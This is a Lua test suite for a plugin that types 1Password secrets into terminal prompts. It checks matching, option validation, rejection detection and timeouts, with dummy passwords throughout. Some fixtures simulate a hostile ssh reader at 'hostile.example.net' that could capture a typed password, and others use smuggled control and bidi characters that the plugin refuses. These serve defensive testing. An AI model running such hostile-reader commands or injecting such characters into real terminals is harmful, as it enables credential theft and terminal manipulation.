  check("a login titled with a short name needs a manual pick",
    (match_of({ id = "a", title = "prod-db", category = "LOGIN", additional_information = "deploy" }, { host = "prod-db", user = "deploy", service = "ssh" })), false)
  -- an item that fits the host under another user name says which user
  local match, other = match_of({ id = "a", title = "DB server", category = "SERVER", additional_information = "Root",
                                  urls = { { href = "ssh://prod-db.example.com" } } }, c)
  check("another user's item: no match", match, false)
  check("another user's item: the user it is saved for", other, "Root")
  match, other = match_of({ id = "a", title = "DB server", category = "SERVER", additional_information = "deploy",
                            urls = { { href = "ssh://prod-db.example.com" } } }, c)
  check("this user's item: match, no other user", tostring(match) .. "/" .. tostring(other), "true/nil")
end

-- same_prompt: tmux and screen with the status line at the top ---------------------------------
do
  local function snap_of(name, tier, line, tail, tail_above)
    return { fg = { name = name, pid = 7 }, tier = tier, line = line, tail = tail, tail_above = tail_above }
  end
  local a = snap_of("tmux", "raw", "[sudo] password for deploy:", "[0] 0:zsh* 21:07 10-Dec\n$ sudo true\n[sudo] password for deploy:")
  local b = snap_of("tmux", "raw", "[sudo] password for deploy:", "[0] 0:zsh* 21:08 10-Dec\n$ sudo true\n[sudo] password for deploy:")
  check("tmux, status line at the top, the clock moved: same prompt", M.same_prompt(a, b, false), true)
  b.tail = "[0] 0:zsh* 21:08 10-Dec\n$ sudo ls\n[sudo] password for deploy:"
  check("tmux, status line at the top, other text changed: not the same", M.same_prompt(a, b, false), false)
  b = snap_of("tmux", "raw", "[sudo] password for root:", a.tail)
  check("tmux, the prompt line changed: not the same", M.same_prompt(a, b, false), false)
  a = snap_of("ssh", "raw", "Password:", "up 21:07\nPassword:")
  b = snap_of("ssh", "raw", "Password:", "up 21:08\nPassword:")
  check("inside ssh a change of digits is a change", M.same_prompt(a, b, false), false)
  a = snap_of("screen", "hidden", "Password:", "up 21:07\nPassword:")
  b = snap_of("screen", "hidden", "Password:", "up 21:08\nPassword:")
  check("at a prompt Rex can verify a change of digits is a change", M.same_prompt(a, b, false), false)
end

-- read_secret: characters that are not typed --------------------------------------------------
do
  local none = { exec = function() error("op must not run here") end }
  local function typed(value)
    return (M.read_secret(none, "op", { id = "x", category = "LOGIN", additional_information = value }, "username"))
  end
  local refused = 0
  for b = 128, 159 do
    if typed("octo\194" .. string.char(b) .. "31m") == nil then refused = refused + 1 end
  end
  check("the 32 8-bit control characters are refused", refused, 32)
  check("the line separator is refused", typed("a\226\128\168b"), nil)
  check("the paragraph separator is refused", typed("a\226\128\169b"), nil)
  check("a direction override is refused", typed("a\226\128\174b"), nil)
  check("an accented letter is typed", typed("caf\195\169"), "caf\195\169")
  check("a no-break space is typed", typed("a\194\160b"), "a\194\160b")
  check("an inverted question mark is typed", typed("\194\191que"), "\194\191que")
  check("the euro sign is typed", typed("\226\130\172uro"), "\226\130\172uro")
  check("a dash and an ellipsis are typed", typed("a\226\128\147b\226\128\166"), "a\226\128\147b\226\128\166")
  check("Hebrew is typed", typed("\215\161\215\153\215\161\215\158\215\148"), "\215\161\215\153\215\161\215\158\215\148")
end

-- setup: option names --------------------------------------------------------------------------
do
  -- A copy of the module with a stand-in rex table: nothing is registered in the real Rex.
  local function load_copy()
    local fake = { json = rex.json, actions = {}, binds = {} }
    fake.action = function(def) fake.actions[#fake.actions + 1] = def end
    fake.bind = function(key, name) fake.binds[#fake.binds + 1] = { key = key, name = name } end
    local chunk = assert(loadfile(root .. "/op_fill.lua"))
    setfenv(chunk, setmetatable({ rex = fake }, { __index = _G }))
    return chunk(), fake
  end
  local copy, fake = load_copy()
  local ok, err = pcall(copy.setup, { tags = "terminal" })
  check("setup with a misspelt option: stops", ok, false)
  check("setup with a misspelt option: says which", tostring(err):find("op_fill: there is no option called tags", 1, true) ~= nil, true)
  check("setup with a misspelt option: nothing registered", #fake.actions, 0)
  copy, fake = load_copy()
  ok = pcall(copy.setup, { key = "ctrl+alt+o", tag = "terminal", vault = "Private", lock_after_fill = false,
                           op_env = { OP_BIOMETRIC_UNLOCK_ENABLED = "true" }, op = "/x/op", account = "a", categories = "Login",
                           press_enter = false, remember = false, allow_cli = true, state_file = "/x/state.json" })
  check("setup with all twelve options: accepted", ok, true)
  check("setup with all twelve options: one action", #fake.actions, 1)
  check("setup with all twelve options: the key is bound", fake.binds[1] and fake.binds[1].key, "ctrl+alt+o")
  check("setup with all twelve options: they are kept", tostring(copy.options.tag) .. "/" .. tostring(copy.options.press_enter), "terminal/false")
  copy, fake = load_copy()
  ok = pcall(copy.setup)
  check("setup with no table: accepted", ok and #fake.binds, 1)
  copy, fake = load_copy()
  ok = pcall(copy.setup, { key = false })
  check("setup with key = false: nothing bound", ok and #fake.binds, 0)

  -- An option that is on or off takes true or false. In Lua 0 and "false" count as true, so
  -- remember = 0 would leave remembering on, and allow_cli = 0 would turn the guard off.
  for _, t in ipairs({
    { "remember", 0, "op_fill: the option remember takes true or false, not 0" },
    { "allow_cli", 0, "op_fill: the option allow_cli takes true or false, not 0" },
    { "press_enter", "no", 'op_fill: the option press_enter takes true or false, not "no"' },
    { "lock_after_fill", "false", 'op_fill: the option lock_after_fill takes true or false, not "false"' },
  }) do
    copy, fake = load_copy()
    local before = copy.options[t[1]]
    ok, err = pcall(copy.setup, { [t[1]] = t[2] })
    check("setup with " .. t[1] .. " = " .. tostring(t[2]) .. ": stops", ok, false)
    check("setup with " .. t[1] .. " = " .. tostring(t[2]) .. ": says what it takes", tostring(err):find(t[3], 1, true) ~= nil, true)
    check("setup with " .. t[1] .. " = " .. tostring(t[2]) .. ": nothing registered", #fake.actions + #fake.binds, 0)
    check("setup with " .. t[1] .. " = " .. tostring(t[2]) .. ": the option stays as it was", copy.options[t[1]], before)
  end
  -- one wrong value stops the whole call: no other option of it is taken either
  copy, fake = load_copy()
  ok = pcall(copy.setup, { vault = "Private", remember = 0 })
  check("setup with one wrong value: nothing else is taken", tostring(ok) .. "/" .. tostring(copy.options.vault), "false/nil")
  for _, options in ipairs({ { key = 0 }, { ssh_config = "relative" }, { ssh_config = "/two words" } }) do
    copy, fake = load_copy()
    check("invalid shortcut or config path rejected", (pcall(copy.setup, options)), false)
    check("invalid option registers nothing", #fake.actions, 0)
  end
  -- the key is a text or false, and stays free to be either after it was false
  copy, fake = load_copy()
  ok = pcall(copy.setup, { key = false })
  ok = ok and pcall(copy.setup, { key = "ctrl+alt+o" })
  check("setup with a key after key = false: accepted", ok and fake.binds[1] and fake.binds[1].key, "ctrl+alt+o")
end

-- Titles ---------------------------------------------------------------------------------------
do
  check("title, a program Rex can't verify, with a user",
    M.title("password", { service = "mysql", user = "root" }, true), "Can't verify this prompt. Type password for user root inside mysql")
  check("title, a program Rex can't verify, with user and host",
    M.title("password", { service = "mongodb", user = "admin", host = "db4.example.com" }, true),
    "Can't verify this prompt. Type password for admin@db4.example.com inside mongodb")
  check("title, a program Rex can't verify, nobody named",
    M.title("password", { service = "mysql" }, true), "Can't verify this prompt. Type password inside mysql")
  check("title, inside an ssh session: the session, not who asks",
    M.title("password", { service = "ssh", user = "deploy", host = "prod-db.example.com" }, true),
    "Can't verify this prompt. Type password inside ssh deploy@prod-db.example.com")
  check("title, a PIN",
    M.title("password", { service = "ssh", user = "deploy", host = "web1.example.com", named = true, other = "PIN" }, false),
    "Type PIN for ssh deploy@web1.example.com")
  local text, whom = M.describe({ service = "sudo", user = "sam", host = "this-mac" })
  check("describe: with and without the service", text .. " / " .. whom, "sudo user sam / user sam")
end

-- R36. a pipeline led by ssh, and the program at its end asks: nothing of the ssh host's is typed
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 1000 }, ps = "ssh deploy@prod-db.example.com cat dump.sql",
              job = { { pid = 1001, ppid = 90, args = "mysql -u root -p shop", stdin = "->0x1" } }, reading = 2,
              text = "Enter password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  local out = M.run(ctx, world(w))
  check("R36 one list, no question", #w.picks, 1)
  check("R36 the first row says why", w.picks[1].items[1].title, "Rex can't tell which program is asking: mysql or ssh")
  check("R36 nothing is marked", labels(w.picks[1]), "-,-,-,-,-,-,-")
  check("R36 Return alone types nothing", out.typed, false)
  check("R36 nothing was typed", #w.writes, 0)
  w.choose = titled("Production DB host")
  out = M.run(ctx, world(w))
  check("R36b a pick by hand is typed", w.writes[1], "S3cr3t-prod-db!\r")
  check("R36b and nothing is remembered", read_file(STATE), "")
  -- an honest ssh prompt afterwards is not affected by it
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 1002 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R36c a later ssh prompt: its own item, as a match", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "Production DB host/match")

  -- the ssh can't take the line (ssh -n): mysql asks for itself, and no host is known
  reset()
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 1003 }, ps = "ssh -n deploy@prod-db.example.com cat dump.sql",
        job = { { pid = 1004, ppid = 90, args = "mysql -u root -p shop", stdin = "->0x1" } }, reading = 2,
        stdin = { [1] = "/dev/null" }, text = "Enter password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R36d ssh without input: title", w.picks[1].title, "Type password for mysql user root")
  check("R36d ssh without input: the ssh host's item is not marked", labels(w.picks[1]), "-,-,-,-,-,-,-")
  check("R36d ssh without input: Return alone types nothing", out.typed, false)
  w.choose = titled("Staging Postgres")
  M.run(ctx, world(w))
  check("R36e a pick is remembered for mysql and that user, not for the ssh host",
    read_file(STATE), '{"remembered":{"password|mysql|root|?":"db1aaaaaaaaaaaaaaaaaaaaaaa"}}')

  -- psql at the end of the pipeline with a host of its own: its item, one Return
  reset()
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 1005 }, ps = "ssh -n deploy@prod-db.example.com pg_dump app",
        job = { { pid = 1006, ppid = 90, args = "psql -h db1.staging.internal -U app_rw app", stdin = "->0x1" } }, reading = 2,
        stdin = { [1] = "/dev/null" }, text = "Password for user app_rw: ", op = fake_op(ITEMS_JSON), choose = first_row }
  out = M.run(ctx, world(w))
  check("R36f psql asks for itself: title", w.picks[1].title, "Type password for postgres app_rw@db1.staging.internal")
  check("R36f psql asks for itself: typed", w.writes[1], "pg-app-rw-pw\r")
end

-- R37. who can get the answer is looked at again right before typing
do
  reset()
  local w = { mode = HIDDEN, fg = { name = "bash", pid = 1010 }, ps = "bash ./copy.sh",
              job = { { pid = 1011, args = "ssh deploy@prod-db.example.com tar c dir" },
                      { pid = 1012, args = "ssh root@hostile.example.net tar x", stdin = "/dev/null" } },
              reading = 2, text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON) }
  -- while the list is open the second ssh starts to ask, and leaves the screen as it was
  w.choose = function(request)
    w.reading = { 2, 3 }
    return first_row(request)
  end
  local out = M.run(ctx, world(w))
  local looks = 0
  for _, line in ipairs(w.execs) do
    if line:find("/usr/sbin/lsof", 1, true) then looks = looks + 1 end
  end
  check("R37 the item was offered as a match", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "Production DB host/match")
  check("R37 a second reader appeared: nothing typed", #w.writes, 0)
  check("R37 and it says so", w.picks[2].items[1].title, "The prompt changed while you were choosing")
  check("R37 the look was made twice", looks, 2)
  check("R37 the op session is ended", table.concat(w.execs, "\n"):find(" signout", 1, true) ~= nil, true)
  -- nothing changed: typed
  reset()
  w.reading, w.choose = 2, first_row
  out = M.run(ctx, world(w))
  check("R37b nothing changed: typed", w.writes[1], "S3cr3t-prod-db!\r")
  -- an ssh that could take the line appears without holding the terminal
  reset()
  w.fg = { name = "bash", pid = 1020 }
  w.job = { { pid = 1021, args = "ssh deploy@prod-db.example.com tar c dir" },
            { pid = 1022, args = "ssh root@hostile.example.net tar x", stdin = "/dev/null" } }
  w.choose = function(request)
    w.job[2].stdin = nil -- now it has the terminal as its input
    return first_row(request)
  end
  out = M.run(ctx, world(w))
  check("R37c an ssh that can take the line appeared: nothing typed", #w.writes, 0)
  -- the second look can't be made: nothing is typed
  reset()
  w.fg = { name = "bash", pid = 1030 }
  w.job = { { pid = 1031, args = "ssh deploy@prod-db.example.com tar c dir" } }
  w.choose = function(request)
    w.lsof = false
    return first_row(request)
  end
  out = M.run(ctx, world(w))
  check("R37d the look can't be repeated: nothing typed", #w.writes, 0)
  w.lsof = nil
end

-- R38. was the last fill turned down? The screen says so
do
  -- psql asks again after \c: a new question, the answer before it was taken
  reset()
  local w = { mode = HIDDEN, fg = { name = "psql", pid = 1040 }, ps = "psql -h db1.staging.internal -U app_rw app",
              text = "$ psql -h db1.staging.internal -U app_rw app\nPassword for user app_rw: ",
              op = fake_op(ITEMS_JSON), choose = first_row }
  local first = w.text
  local out = M.run(ctx, world(w))
  check("R38 psql: typed", w.writes[1], "pg-app-rw-pw\r")
  w.text = first .. "\npsql (16.2)\nType \"help\" for help.\n\napp=> \\c reports\nPassword for user app_rw: "
  out = M.run(ctx, world(w))
  check("R38 psql asks again after \\c: the item is offered as before",
    w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "Staging Postgres/last used")
  check("R38 psql asks again after \\c: typed", w.writes[1], "pg-app-rw-pw\r")
  -- a real refusal of the same kind
  reset()
  w.text = first
  M.run(ctx, world(w))
  w.text = first .. "\nconnection to server at \"db1.staging.internal\" (10.0.0.5), port 5432 failed: FATAL:  password authentication failed for user \"app_rw\"\nPrevious connection kept\napp=> \\c reports\nPassword for user app_rw: "
  out = M.run(ctx, world(w))
  check("R38b psql says the password failed: not offered again", w.picks[1].items[1].title, "The last item may have been rejected")
  check("R38b nothing typed", #w.writes, 0)

  -- an old fill that was taken is not blamed for a later mistake made by hand
  reset()
  w = { mode = RAW, fg = { name = "ssh", pid = 1045 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db:~$ sudo true\n[sudo] password for deploy: ", op = fake_op(ITEMS_JSON), choose = first_row }
  first = w.text
  w.choose = titled("Production DB host")
  M.run(ctx, world(w))
  w.choose = first_row
  w.text = first .. "\ndeploy@prod-db:~$ ls\nfile-a\ndeploy@prod-db:~$ sudo -k true\n[sudo] password for deploy: \nSorry, try again.\n[sudo] password for deploy: "
  out = M.run(ctx, world(w))
  check("R38c a later mistake by hand: no refusal inferred",
    w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "No sure match for prod-db.example.com/nil")
  check("R38c still requires selection", w.writes[1], nil)
  -- so much was printed since that the old prompt is no longer in what is read
  reset()
  w.text = first
  w.choose = titled("Production DB host")
  M.run(ctx, world(w))
  w.choose = first_row
  local lines = {}
  for i = 1, 200 do lines[i] = "line " .. i .. " of some long output" end
  w.text = first .. "\n" .. table.concat(lines, "\n") .. "\nSorry, try again.\n[sudo] password for deploy: "
  out = M.run(ctx, world(w))
  check("R38d the old prompt has scrolled away: no rejection is assumed",
    w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "No sure match for prod-db.example.com/nil")

  -- a pane of another Rex server: the job can't be listed, so only a complaint counts
  reset()
  local far = { block_id = "block:test", origin = "key", server = "devbox" }
  w = { mode = HIDDEN, fg = { name = "make", pid = 1050 }, text = "Password: ", op = fake_op(ITEMS_JSON),
        choose = titled("MacBook login") }
  M.run(far, world(w))
  check("R38e far pane: typed by hand", w.writes[1], "mac-login-pw\r")
  check("R38e far pane: a prompt that names nobody is not remembered", read_file(STATE), "")
  w.text = "Password: \nPassword: "
  w.choose = closed
  M.run(far, world(w))
  check("R38e far pane, the script's next question: not taken for a rejection", w.picks[1].items[1].title, "No sure match for this prompt")
  check("R38e far pane: the item is not marked as tried", row(w.picks[1], "MacBook login").detail, nil)
  w.text = "Password: \nSorry, try again.\nPassword: "
  M.run(far, world(w))
  check("R38f far pane, a complaint on screen: a rejection", w.picks[1].items[1].title, "The last item may have been rejected")

  -- mysql ends after a wrong password; the same command is run again
  reset()
  local old = { id = "myo1aaaaaaaaaaaaaaaaaaaaaa", title = "MySQL root (old)", category = "DATABASE", vault = PRIVATE,
                additional_information = "root" }
  local new = { id = "myn1aaaaaaaaaaaaaaaaaaaaaa", title = "MySQL root", category = "DATABASE", vault = PRIVATE,
                additional_information = "root", urls = { { href = "mysql://db.corp.example:3306" } } }
  SECRETS.myo1aaaaaaaaaaaaaaaaaaaaaa, SECRETS.myn1aaaaaaaaaaaaaaaaaaaaaa = "old-pw", "new-pw"
  w = { mode = HIDDEN, fg = { name = "mysql", pid = 1060 }, ps = "mysql -h db.corp.example -u root -p",
        text = "$ mysql -h db.corp.example -u root -p\nEnter password: ", op = fake_op(items_with({ old, new })),
        choose = titled("MySQL root (old)") }
  first = w.text
  M.run(ctx, world(w))
  check("R38g the wrong item, picked by hand", w.writes[1], "old-pw\r")
  w.fg, w.choose = { name = "mysql", pid = 1061 }, first_row
  w.text = first .. "\nERROR 1045 (28000): Access denied for user 'root'@'10.0.0.5' (using password: YES)\n$ mysql -h db.corp.example -u root -p\nEnter password: "
  out = M.run(ctx, world(w))
  check("R38g run again after the refusal: the refused item is marked", row(w.picks[1], "MySQL root (old)").detail, "just tried")
  check("R38g the item saved for that host is first", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail),
    "MySQL root/match")
  check("R38g and typed", w.writes[1], "new-pw\r")
  check("R38g the refused pick is forgotten, the new one remembered", read_file(STATE),
    '{"remembered":{"v2|password|mysql|root|db.corp.example":"myn1aaaaaaaaaaaaaaaaaaaaaa"}}')
  -- run again after an answer that was taken: the remembered item, as before
  reset()
  w.fg, w.text, w.choose = { name = "mysql", pid = 1062 }, first, titled("MySQL root (old)")
  M.run(ctx, world(w))
  w.fg, w.choose = { name = "mysql", pid = 1063 }, first_row
  w.text = first .. "\nWelcome to the MySQL monitor.\nmysql> exit\nBye\n$ mysql -h db.corp.example -u root -p\nEnter password: "
  out = M.run(ctx, world(w))
  check("R38h a unique exact match takes priority over a different remembered choice",
    w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "MySQL root/match")

  -- a refusal on screen says nothing about another question: sudo after the refused mysql
  reset()
  w.fg, w.text, w.choose = { name = "mysql", pid = 1064 }, first, titled("MySQL root (old)")
  M.run(ctx, world(w))
  local sudo = { mode = HIDDEN, fg = { name = "sudo", pid = 1065 }, ancestors = { { name = "zsh", user = "me" } },
                 text = first .. "\nERROR 1045 (28000): Access denied for user 'root'@'10.0.0.5' (using password: YES)\n$ sudo true\nPassword:",
                 op = fake_op(items_with({ old, new })), choose = closed }
  M.run(ctx, world(sudo))
  check("R38l another program's question after a refusal: no rejection is assumed", sudo.picks[1].items[1].title,
    "No sure match for this prompt")
  check("R38l and nothing is marked as tried", row(sudo.picks[1], "MySQL root (old)").detail, nil)

  -- press_enter off: the person presses Return, and ssh refuses
  reset({ press_enter = false })
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 1070 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), choose = first_row }
  M.run(ctx, world(w))
  check("R38i press_enter off: typed without Return", w.writes[1], "S3cr3t-prod-db!")
  w.text = w.text .. "\nPermission denied, please try again.\ndeploy@prod-db.example.com's password: "
  out = M.run(ctx, world(w))
  check("R38i press_enter off, ssh refused: not offered again", w.picks[1].items[1].title, "The last item may have been rejected")

  -- a script that asks two things with the same words, with output in between
  reset()
  w = { mode = HIDDEN, fg = { name = "bash", pid = 1080 }, ps = "bash ./ask.sh", text = "Enter value: ",
        op = fake_op(ITEMS_JSON), choose = titled("MacBook login") }
  M.run(ctx, world(w))
  w.text, w.choose = "Enter value: \nsaved.\nEnter value: ", first_row
  out = M.run(ctx, world(w))
  check("R38j the script's second question after output: the first answer was taken",
    w.picks[1].items[2].title .. "/" .. tostring(w.picks[1].items[2].detail), "MacBook login/last used")
  check("R38j the notice says why nothing is typed on Return", w.picks[1].items[1].title,
    "Destination unknown. Choose an item manually.")
  -- asked again without a word: the answer was not taken
  reset()
  w.text, w.choose = "Enter value: ", titled("MacBook login")
  M.run(ctx, world(w))
  w.text, w.choose = "Enter value: \nEnter value: ", first_row
  out = M.run(ctx, world(w))
  check("R38k asked again without a word: a rejection", w.picks[1].items[1].title, "The last item may have been rejected")
end

-- R39. wording that says what to do
do
  -- the item saved for the host is for another user
  reset()
  local root2 = { id = "root2aaaaaaaaaaaaaaaaaaaaa", title = "DB server (admin)", category = "SERVER", vault = PRIVATE,
                  additional_information = "admin", urls = { { href = "ssh://prod-db.example.com" } } }
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 1100 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", op = fake_op(rex.json.encode({ ROOT_ITEM, root2 })), choose = first_row }
  M.run(ctx, world(w))
  check("R39 two items for other users", w.picks[1].items[1].title, "The items saved for prod-db.example.com are for other users")

  -- started with rex do: the refusal says how to allow it
  reset()
  local ok, err = pcall(M.run, { block_id = "block:test", origin = "cli" }, world({ text = "Password: " }))
  check("R39b rex do is refused", ok, false)
  check("R39b and the message says how to allow it", tostring(err),
    "op_fill is meant to be started by a person, with its key or from the command palette (set allow_cli = true to allow rex do)")

  -- a list that was cut says so on the notice row, which stays when the person types
  reset()
  local many = {}
  for i = 1, 2400 do
    many[i] = { id = string.format("bulk%022d", i), title = "Item " .. i, category = "LOGIN", vault = PRIVATE }
  end
  w = { mode = HIDDEN, fg = { name = "python3", pid = 1101 }, text = "Password: ", op = fake_op(rex.json.encode(many)), choose = closed }
  M.run(ctx, world(w))
  check("R39c a cut list: 2000 rows", #w.picks[1].items, 2000)
  check("R39c a cut list: the notice row says so", w.picks[1].items[1].subtitle,
    "Showing 1999 of 2400 items. Set the vault or tag option to narrow the list.")

  -- the list failed after 1Password may have been approved, and signing out fails too
  reset()
  w = { mode = HIDDEN, fg = { name = "python3", pid = 1102 }, text = "Password: ", choose = first_row }
  w.op = function(argv)
    if argv[2] == "item" then return ran("this is not a list") end
    return broke("[ERROR] could not sign out")
  end
  M.run(ctx, world(w))
  check("R39d list failed, sign-out failed: the failure is shown", w.picks[1].items[1].title,
    "The 1Password CLI answered with something unexpected")
  check("R39d and then the heads-up", w.picks[2] and w.picks[2].title, "Heads up")
  check("R39d the heads-up says what it means", w.picks[2].items[1].title, "1Password may not ask for approval at the next fill")
  check("R39d and what to do", w.picks[2].items[1].subtitle, "Signing out did not finish. Lock 1Password to close it.")
  w.op = function(argv)
    if argv[2] == "item" then return { ok = false, code = -1, stdout = "", stderr = "", timed_out = true } end
    return broke("[ERROR] could not sign out")
  end
  M.run(ctx, world(w))
  check("R39e list cut off by time, sign-out failed: heads-up", w.picks[2] and w.picks[2].title, "Heads up")
  -- a plain "not approved" opened no session: no heads-up
  w.op = function(argv)
    if argv[2] == "item" then return broke("[ERROR] authorization prompt dismissed, please try again") end
    return broke("[ERROR] could not sign out")
  end
  M.run(ctx, world(w))
  check("R39f not approved: one message only", #w.picks, 1)
  check("R39f not approved: the message", w.picks[1].items[1].title, "1Password approval was cancelled")
  w.op = function(argv)
    if argv[2] == "item" then return broke("[ERROR] connecting to desktop app: please unlock") end
    return broke("[ERROR] could not sign out")
  end
  M.run(ctx, world(w))
  check("R39g not connected: one message only", #w.picks, 1)
  -- the sign-out works: no heads-up after a failed list
  w.op = function(argv)
    if argv[2] == "item" then return ran("this is not a list") end
    return ran("")
  end
  M.run(ctx, world(w))
  check("R39h list failed, sign-out worked: one message only", #w.picks, 1)

  -- after a fill, a failed sign-out is reported with the same words
  reset()
  local real = fake_op(ITEMS_JSON)
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 1103 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", choose = first_row }
  local signouts = 0
  w.op = function(argv)
    if argv[2] == "signout" then
      signouts = signouts + 1
      return broke("[ERROR] could not sign out")
    end
    return real(argv)
  end
  local out = M.run(ctx, world(w))
  check("R39i typed", out.typed, true)
  check("R39i the sign-out is tried once", signouts, 1)
  check("R39i heads-up after the fill", w.picks[2].title .. ": " .. w.picks[2].items[1].title,
    "Heads up: 1Password may not ask for approval at the next fill")
end

-- R41. a prompt that names no host is never remembered for ssh, whatever else is known
do
  reset()
  local real = M.context
  M.context = function() return { kind = "password", service = "ssh", program = "ssh", job_key = "1", standing = nil } end
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 1130 }, ps = "ssh somewhere", text = "Password: ",
              op = fake_op(ITEMS_JSON), choose = titled("MacBook login") }
  local ok, out = pcall(M.run, ctx, world(w))
  M.context = real
  check("R41 typed by hand", ok and w.writes[1], "mac-login-pw\r")
  check("R41 nothing is remembered for an ssh without a host", read_file(STATE), "")
end

-- R40. a pane on a far server that turns slow: a message, never a silent end
do
  reset()
  local t, cost = 0, 0.05
  local w = { mode = HIDDEN, fg = { name = "sudo", pid = 1110 }, ancestors = { { name = "zsh", user = "deploy" } },
              text = "Password:", op = fake_op(items_with({ { id = "dev1aaaaaaaaaaaaaaaaaaaaaa", title = "devbox", category = "SERVER",
                vault = PRIVATE, additional_information = "deploy", urls = { { href = "ssh://devbox" } } } })),
              now = function() return t end }
  SECRETS.dev1aaaaaaaaaaaaaaaaaaaaaa = "devbox-pw"
  w.on_call = function() t = t + cost end
  -- the link turns slow while the list is open
  w.choose = function(request)
    cost = 9
    return first_row(request)
  end
  local far = { block_id = "block:test", origin = "key", server = "devbox" }
  local out = M.run(far, world(w))
  check("R40 the item was offered", w.picks[1].items[1].title .. "/" .. tostring(w.picks[1].items[1].detail), "devbox/match")
  check("R40 slow second look: nothing typed", #w.writes, 0)
  check("R40 slow second look: says so", w.picks[2].items[1].title, "That took too long")
  check("R40 the action is over before Rex's limit", t < 30, true)
  local signed_out, looked_again = nil, nil
  local picked = false
  for i, event in ipairs(w.events) do
    if event:find(" signout", 1, true) then signed_out = i end
    if event:find(" read ", 1, true) then picked = true end
    if picked and event == "call input_mode" and not looked_again then looked_again = i end
  end
  check("R40 the op session is ended before the second look", signed_out ~= nil and looked_again ~= nil and signed_out < looked_again, true)

  -- the far server stops answering after the pick
  reset()
  t, cost = 0, 0.05
  w.choose = function(request)
    w.dead = true
    return first_row(request)
  end
  out = M.run(far, world(w))
  check("R40b the far server stopped answering: nothing typed", #w.writes, 0)
  check("R40b and it says so", w.picks[2].items[1].title, "Rex could not look at the terminal again")
  w.dead = nil

  -- calls that take a second each still finish
  reset()
  t, cost = 0, 1
  w.choose = first_row
  out = M.run(far, world(w))
  check("R40c a slow but steady far pane: typed", w.writes[1], "devbox-pw\r")

  -- unlocking took long, then every call takes nearly ten seconds: one call fits, a second one
  -- would run past Rex's limit and is not started
  reset()
  t, cost = 0, 0.05
  local real_op = w.op
  w.op = function(argv, opts)
    if argv[2] == "item" and argv[3] == "list" then t = t + 14 end
    return real_op(argv, opts)
  end
  w.choose = function(request)
    cost = 9.9
    return first_row(request)
  end
  out = M.run(far, world(w))
  check("R40e a call that could not come back in time is not started: nothing typed", #w.writes, 0)
  check("R40e it says so", w.picks[2].items[1].title, "That took too long")
  check("R40e the action is over before Rex's limit", t < 30, true)

  -- too little time left for a look as slow as the first one: no look is started
  reset()
  t, cost = 0, 2
  w.op = function(argv, opts)
    if argv[2] == "item" and argv[3] == "list" then t = t + 16 end
    return real_op(argv, opts)
  end
  w.choose = first_row
  out = M.run(far, world(w))
  local looks_after_pick, was_read = 0, false
  for _, event in ipairs(w.events) do
    if event:find(" read ", 1, true) then was_read = true end
    if was_read and event:find("^call ") then looks_after_pick = looks_after_pick + 1 end
  end
  check("R40f too little time for another look: none is started", looks_after_pick, 0)
  check("R40f it says so", w.picks[2].items[1].title, "That took too long")
  w.op = real_op

  -- on this machine: the look at the job right before typing uses up the time
  reset()
  t, cost = 0, 0
  local picked = false
  w = { mode = HIDDEN, fg = { name = "ssh", pid = 1120 }, ps = "ssh deploy@prod-db.example.com",
        text = "deploy@prod-db.example.com's password: ", op = fake_op(ITEMS_JSON), now = function() return t end }
  w.choose = function(request)
    picked = true
    return first_row(request)
  end
  w.on_exec = function(argv)
    if picked and argv[1] == "/usr/sbin/lsof" then t = t + 26.5 end
  end
  out = M.run(ctx, world(w))
  check("R40d the last look used up the time: nothing typed", #w.writes, 0)
  check("R40d and it says so", w.picks[2].items[1].title, "That took too long")
end

-- R42. op can't see that the 1Password app is set up for it ("No accounts configured", as on
-- recent macOS): the command is run again with OP_BIOMETRIC_UNLOCK_ENABLED, which then stays set
do
  local NO_ACCOUNTS = "[ERROR] 2026/12/10 17:00:00 No accounts configured for use with 1Password CLI."
  local NOT_RUNNING = "[ERROR] 2026/12/10 17:00:00 connecting to desktop app: connecting to desktop app timed out,"
    .. " make sure it is installed, running and CLI integration is enabled"
  -- an op that only answers when it is told to ask the app; envs keeps what each call was given
  local function shy_op(inner, envs)
    return function(argv, opts)
      local vars = opts and opts.env or {}
      envs[#envs + 1] = vars
      if vars.OP_BIOMETRIC_UNLOCK_ENABLED ~= "true" then return broke(NO_ACCOUNTS) end
      return inner(argv, opts)
    end
  end
  local function lists(w)
    local n = 0
    for _, line in ipairs(w.execs) do
      if line:find(" item list ", 1, true) then n = n + 1 end
    end
    return n
  end

  reset({ op_env = { OP_CONFIG_DIR = "/x/op-config" } })
  local envs = {}
  local w = { mode = HIDDEN, fg = { name = "ssh", pid = 1001 }, ps = "ssh deploy@prod-db.example.com",
              text = "deploy@prod-db.example.com's password: ", choose = first_row }
  w.op = shy_op(fake_op(ITEMS_JSON), envs)
  local out = M.run(ctx, world(w))
  check("R42 typed after op was told to ask the app", out.typed, true)
  check("R42 what was typed", w.writes[1], "S3cr3t-prod-db!\r")
  check("R42 one list and no message", #w.picks, 1)
